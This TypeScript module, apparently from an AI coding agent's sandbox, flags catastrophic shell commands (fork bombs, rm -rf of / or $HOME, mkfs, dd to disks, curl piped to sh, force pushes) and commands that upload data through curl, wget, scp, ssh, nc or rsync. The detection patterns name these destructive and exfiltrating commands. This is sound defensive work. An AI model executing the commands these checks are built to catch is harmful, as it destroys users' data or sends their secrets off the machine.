// biome-ignore-all lint/suspicious/noTemplateCurlyInString: literal template placeholders are fixture, seed, or config data
// Command shapes no sandbox can make safe: catastrophic operations, and
// uploads that carry readable data past a filesystem jail.

import { parseShell } from "./shellParse.js";
import type { DangerCheck } from "@codepilot/contracts/sandbox.js";

/** Cross-command / syntax patterns that cannot be seen on a single argv. */
const RAW_DANGEROUS_PATTERNS: Array<{ re: RegExp; why: string }> = [
  { re: /:\(\)\s*\{\s*:\|:&\s*\}\s*;:/, why: "fork bomb" },
  { re: />\s*\/dev\/(sd|nvme|disk)/, why: "raw disk write" },
  { re: /\bcurl\b[^|]*\|\s*(sudo\s+)?(sh|bash)\b/, why: "curl pipe to shell" },
  { re: /\bwget\b[^|]*\|\s*(sudo\s+)?(sh|bash)\b/, why: "wget pipe to shell" },
  { re: /\bDROP\s+(TABLE|DATABASE)\b/i, why: "database drop" },
];

const SYSTEM_SHRED_ROOT = /^\/(?:etc|boot|bin|sbin|usr|System)(?:\/|$)/;
const SYSTEM_TRUNCATE_ROOT = /^\/(?:etc|boot|bin|sbin|usr)(?:\/|$)/;
const GIT_GLOBAL_VALUE_OPTS = new Set(["-C", "-c", "--git-dir", "--work-tree", "--namespace", "--super-prefix", "--config-env"]);

/** Split a single command string into argv tokens, respecting shell quotes. */
export function splitDangerArgv(cmd: string): string[] {
  const argv: string[] = [];
  let cur = "";
  let inToken = false;
  let quote: "'" | '"' | null = null;
  for (let i = 0; i < cmd.length; i++) {
    const ch = cmd[i]!;
    if (quote) {
      if (ch === "\\" && quote === '"' && i + 1 < cmd.length) {
        cur += cmd[++i]!;
      } else if (ch === quote) {
        quote = null;
      } else {
        cur += ch;
      }
      continue;
    }
    if (ch === "\\" && i + 1 < cmd.length) {
      cur += cmd[++i]!;
      inToken = true;
    } else if (ch === "'" || ch === '"') {
      quote = ch;
      inToken = true;
    } else if (/\s/.test(ch)) {
      if (inToken) {
        argv.push(cur);
        cur = "";
        inToken = false;
      }
    } else {
      cur += ch;
      inToken = true;
    }
  }
  if (inToken) argv.push(cur);
  return argv;
}

/** Inspect one parsed simple command's argv for catastrophic operations. */
export function checkDangerousArgv(rawArgv: string[]): DangerCheck {
  let start = 0;
  while (start < rawArgv.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(rawArgv[start]!)) {
    start++;
  }
  const argv = rawArgv.slice(start);
  if (argv.length === 0) return { dangerous: false };
  const rawProg = argv[0]!;
  const prog = rawProg.includes("/") ? rawProg.slice(rawProg.lastIndexOf("/") + 1) : rawProg;
  const args = argv.slice(1);

  if (prog === "rm") {
    let hasRecursive = false;
    let hasForce = false;
    let endOpts = false;
    const operands: string[] = [];
    for (const a of args) {
      if (!endOpts && a === "--") {
        endOpts = true;
        continue;
      }
      if (!endOpts && a.startsWith("--")) {
        if (a === "--recursive") hasRecursive = true;
        else if (a === "--force") hasForce = true;
        continue;
      }
      if (!endOpts && a.startsWith("-") && a.length > 1) {
        const flags = a.slice(1);
        if (flags.includes("r") || flags.includes("R")) hasRecursive = true;
        if (flags.includes("f")) hasForce = true;
        continue;
      }
      operands.push(a);
    }
    const hasRF = hasRecursive || hasForce;
    for (const op of operands) {
      if (/^\/+$/.test(op)) return { dangerous: true, why: "recursive delete of /" };
      if (!hasRF) continue;
      if (op === "~" || op.startsWith("~/") || op === "$HOME" || op.startsWith("$HOME/") || op === "${HOME}" || op.startsWith("${HOME}/")) {
        return { dangerous: true, why: "recursive delete of $HOME" };
      }
      if (op.startsWith("/") && op.includes("*")) {
        return { dangerous: true, why: "recursive delete of a root glob" };
      }
      if (op === "." || op === "./" || op === "*" || op === "./*") {
        return {
          dangerous: true,
          why: "recursive delete of the working directory",
        };
      }
      if (op === ".." || op.startsWith("../")) {
        return {
          dangerous: true,
          why: "recursive delete of the parent directory",
        };
      }
      if (/(?:^|\/)\.git(?:\/.*)?$/.test(op)) {
        return { dangerous: true, why: "delete of a .git directory" };
      }
    }
    return { dangerous: false };
  }

  if (prog === "mkfs" || prog.startsWith("mkfs.")) {
    return { dangerous: true, why: "filesystem format" };
  }

  if (prog === "dd") {
    if (args.some((a) => /^of=\/dev\//.test(a))) {
      return { dangerous: true, why: "raw disk write" };
    }
    return { dangerous: false };
  }

  if (prog === "git") {
    let idx = 0;
    while (idx < args.length) {
      const a = args[idx]!;
      if (a === "--") {
        idx++;
        break;
      }
      if (!a.startsWith("-")) break;
      idx += GIT_GLOBAL_VALUE_OPTS.has(a) ? 2 : 1;
    }
    const sub = args[idx];
    const rest = args.slice(idx + 1);
    if (sub === "push") {
      if (rest.some((a) => a === "--force-with-lease" || a.startsWith("--force-with-lease="))) {
        return { dangerous: true, why: "force push (with lease)" };
      }
      if (rest.some((a) => a === "--force" || a === "--force-if-includes" || (a.startsWith("-") && !a.startsWith("--") && a.slice(1).includes("f")))) {
        return { dangerous: true, why: "force push" };
      }
    } else if (sub === "reset") {
      if (rest.includes("--hard")) return { dangerous: true, why: "hard reset" };
    } else if (sub === "clean") {
      if (rest.some((a) => a === "--force" || (a.startsWith("-") && !a.startsWith("--") && /[fx]/.test(a.slice(1))))) {
        return { dangerous: true, why: "git clean -fx" };
      }
    }
    return { dangerous: false };
  }

  if (prog === "shutdown" || prog === "reboot" || prog === "halt" || prog === "poweroff") {
    return { dangerous: true, why: "power state change" };
  }

  if (prog === "chmod") {
    let recursive = false;
    let endOpts = false;
    const operands: string[] = [];
    for (const a of args) {
      if (!endOpts && a === "--") {
        endOpts = true;
        continue;
      }
      if (!endOpts && (a === "--recursive" || (a.startsWith("-") && !a.startsWith("--") && a.slice(1).includes("R")))) {
        recursive = true;
        continue;
      }
      if (!endOpts && a.startsWith("-")) continue;
      operands.push(a);
    }
    const mode = operands[0];
    const targets = operands.slice(1);
    if (recursive && (mode === "777" || mode === "0777") && targets.some((t) => /^\/+$/.test(t))) {
      return { dangerous: true, why: "recursive chmod of /" };
    }
    return { dangerous: false };
  }

  if (prog === "shred") {
    let endOpts = false;
    for (const a of args) {
      if (!endOpts && a === "--") {
        endOpts = true;
        continue;
      }
      if (!endOpts && a.startsWith("-")) continue;
      if (SYSTEM_SHRED_ROOT.test(a)) {
        return { dangerous: true, why: "secure-delete of system path" };
      }
    }
    return { dangerous: false };
  }

  if (prog === "truncate") {
    let zeroSize = false;
    let endOpts = false;
    const targets: string[] = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i]!;
      if (!endOpts && a === "--") {
        endOpts = true;
        continue;
      }
      if (!endOpts && (a === "-s" || a === "--size")) {
        if (args[i + 1] === "0") zeroSize = true;
        i++;
        continue;
      }
      if (!endOpts && (a === "-s0" || a === "--size=0")) {
        zeroSize = true;
        continue;
      }
      if (!endOpts && a.startsWith("-")) continue;
      targets.push(a);
    }
    if (zeroSize && targets.some((t) => SYSTEM_TRUNCATE_ROOT.test(t))) {
      return { dangerous: true, why: "truncate of system path" };
    }
    return { dangerous: false };
  }

  return { dangerous: false };
}

/**
 * Static scan of a shell command for catastrophic patterns. Uses `parseShell`
 * so wrappers (`sudo`, `env`, `bash -c`, `eval`, substitutions) and split/long
 * flags (`rm -r -f /`, `rm --recursive --force /`) are inspected per argv. A
 * hit does NOT auto-deny — it forces an interactive permission ask even in yolo
 * mode, unless a deny rule kills it first or an explicit allow rule covers it.
 */
export function checkDangerousCommand(command: string): DangerCheck {
  const parsed = parseShell(command);
  for (const cmd of parsed.commands) {
    const hit = checkDangerousArgv(splitDangerArgv(cmd));
    if (hit.dangerous) return hit;
  }
  const candidates = [command, ...parsed.commands];
  for (const text of candidates) {
    for (const { re, why } of RAW_DANGEROUS_PATTERNS) {
      if (re.test(text)) return { dangerous: true, why };
    }
  }
  return { dangerous: false };
}

// ---------------------------------------------------------------------------
// Network upload detection (carve-out from the sandboxed-bash auto-allow)
// ---------------------------------------------------------------------------

export interface NetworkUploadCheck {
  upload: boolean;
  why?: string | undefined;
}

/** curl long options that send a request body or upload a file: `--data*`
 * (--data, --data-ascii, --data-binary, --data-raw, --data-urlencode),
 * `--form*` (--form, --form-string), `--json`, `--upload-file`; `--config`
 * because a config file can carry any of them. */
const CURL_UPLOAD_LONG = /^--(?:data(?:-[a-z]+)?|form(?:-string)?|json|upload-file|config)(?:=|$)/;
/** curl short upload options: -d (data), -F (form), -T (upload-file), -K (config). */
const CURL_UPLOAD_SHORT = new Set(["d", "F", "T", "K"]);
/** Other curl short options that take an argument: the rest of the cluster
 * (or the next argv) is that argument, not more flags. */
const CURL_SHORT_WITH_ARG = new Set([..."AbcCDeEHmoPQrtuUwxXyYz"]);
/** wget body options: --post-data / --post-file / --body-data / --body-file. */
const WGET_UPLOAD_LONG = /^--(?:post|body)-(?:data|file)(?:=|$)/;
/** wgetrc commands (`-e` / `--execute`) that set a request body. wgetrc names
 * are case-, underscore- and dash-insensitive. */
const WGET_RC_UPLOAD = /^\s*(?:post|body)[-_]?(?:data|file)\s*=/i;
/** Fallback for commands `parseShell` marks opaque (substitutions, redirects). */
const RAW_UPLOAD_RE =
  /\b(?:curl|wget)\b[\s\S]*?\s(?:-[A-Za-z]*[dFTK]|--(?:data|form|json|upload-file|config|post-|body-))|\b(?:scp|sftp|ssh|nc|ncat|netcat|socat|rsync)\b/;

/** Whether a URL token names only a loopback destination. Non-URL data
 * arguments are ignored; a request body is never local exfiltration when every
 * URL target stays on this machine. */
function isLoopbackUrlToken(token: string): boolean | undefined {
  const m = /^(?:[a-z][a-z0-9+.-]*):\/\/([^/?#]+)/i.exec(token);
  if (!m) return undefined;
  let host = m[1]!;
  if (host.startsWith("[")) {
    const end = host.indexOf("]");
    host = end > 0 ? host.slice(1, end) : host;
  } else {
    host = host.split(":")[0]!;
  }
  host = host.toLowerCase();
  if (host === "localhost" || host.endsWith(".localhost") || host === "::1") return true;
  const m4 = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.exec(host);
  if (m4 && m4.slice(1).every((p) => Number(p) <= 255)) return Number(m4[1]) === 127;
  return false;
}

function curlsOnlyLoopback(args: readonly string[]): boolean {
  const urls: boolean[] = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    const candidate = a === "--url" ? args[i + 1] : a.startsWith("--url=") ? a.slice("--url=".length) : a;
    if (!candidate) continue;
    const verdict = isLoopbackUrlToken(candidate);
    if (verdict !== undefined) urls.push(verdict);
  }
  return urls.length > 0 && urls.every(Boolean);
}

/** Inspect one simple command's argv for a curl/wget upload. */
function networkUploadArgv(rawArgv: string[]): NetworkUploadCheck {
  let start = 0;
  while (start < rawArgv.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(rawArgv[start]!)) {
    start++;
  }
  const argv = rawArgv.slice(start);
  if (argv.length === 0) return { upload: false };
  const rawProg = argv[0]!;
  const prog = (rawProg.includes("/") ? rawProg.slice(rawProg.lastIndexOf("/") + 1) : rawProg).replace(/\.exe$/i, "");
  const args = argv.slice(1);

  if (prog === "curl") {
    let uploadWhy: string | undefined;
    for (let i = 0; i < args.length; i++) {
      const a = args[i]!;
      if (a === "--") break;
      if (a.startsWith("--")) {
        if (CURL_UPLOAD_LONG.test(a)) {
          uploadWhy ??= `curl ${a.split("=")[0]} sends local data`;
        }
        continue;
      }
      if (a.length < 2 || !a.startsWith("-")) continue;
      for (let j = 1; j < a.length; j++) {
        const c = a[j]!;
        if (CURL_UPLOAD_SHORT.has(c)) uploadWhy ??= `curl -${c} sends local data`;
        if (CURL_SHORT_WITH_ARG.has(c)) {
          if (j === a.length - 1) i++; // the argument is the next argv
          break;
        }
      }
    }
    if (uploadWhy && !curlsOnlyLoopback(args)) return { upload: true, why: uploadWhy };
    return { upload: false };
  }

  if (prog === "wget") {
    let uploadWhy: string | undefined;
    for (let i = 0; i < args.length; i++) {
      const a = args[i]!;
      if (a === "--") break;
      if (WGET_UPLOAD_LONG.test(a)) {
        uploadWhy ??= `wget ${a.split("=")[0]} sends local data`;
      }
      const rc =
        a === "-e" || a === "--execute"
          ? args[i + 1]
          : a.startsWith("--execute=")
            ? a.slice("--execute=".length)
            : a.startsWith("-e") && a.length > 2
              ? a.slice(2)
              : undefined;
      if (rc !== undefined && WGET_RC_UPLOAD.test(rc)) {
        uploadWhy ??= "wget -e sets a request body";
      }
    }
    if (uploadWhy && !curlsOnlyLoopback(args)) return { upload: true, why: uploadWhy };
    return { upload: false };
  }

  // File transfer to or from a remote host, either direction: the sandbox
  // confines the filesystem but cannot tell which side of the transfer the
  // secrets are on, so neither direction gets the auto-allow.
  if (prog === "scp" || prog === "sftp") {
    return {
      upload: true,
      why: `${prog} moves files to or from a remote host`,
    };
  }

  // Raw channels to a remote host. Nothing in the invocation reveals what the
  // channel carries — stdin is commonly piped straight into it.
  if (prog === "ssh" || prog === "nc" || prog === "ncat" || prog === "netcat" || prog === "socat") {
    return { upload: true, why: `${prog} opens a channel to a remote host` };
  }

  if (prog === "rsync") {
    for (const a of args) {
      if (a === "--") break;
      if (a.startsWith("-")) continue;
      // Remote spec: [user@]host:path or host::module. rsync itself reads a
      // bare `name:path` token as remote, so local paths never match this
      // shape from rsync's point of view either.
      if (/^(?:[\w.-]+@)?[\w.-]+::?/.test(a) && a.includes(":")) {
        return {
          upload: true,
          why: "rsync with a remote source or destination",
        };
      }
    }
    return { upload: false };
  }

  return { upload: false };
}

/**
 * Whether a shell command moves local data onto the network: curl/wget with a
 * request body or file upload, scp/sftp file transfer, ssh/nc-style remote
 * channels, or rsync with a remote spec. The OS jail confines the filesystem,
 * not egress, so such a command is never auto-allowed just because it runs
 * sandboxed. Parses like {@link checkDangerousCommand}, so wrappers (`sudo`,
 * `env`, `bash -c`, `xargs`) are seen through; an opaque command falls back to
 * a conservative regex. Unlike a danger hit this neither forces an ask under
 * yolo nor overrides an explicit allow rule — it only removes the sandbox
 * auto-allow. URL-embedded data (`curl "https://x/?q=$SECRET"`) is out of
 * reach here; the network policy is the control for that.
 */
export function checkNetworkUpload(command: string): NetworkUploadCheck {
  const parsed = parseShell(command);
  for (const cmd of parsed.commands) {
    const hit = networkUploadArgv(splitDangerArgv(cmd));
    if (hit.upload) return hit;
  }
  if (parsed.opaque && RAW_UPLOAD_RE.test(command)) {
    return {
      upload: true,
      why: "curl/wget with upload flags (unparsed command)",
    };
  }
  return { upload: false };
}
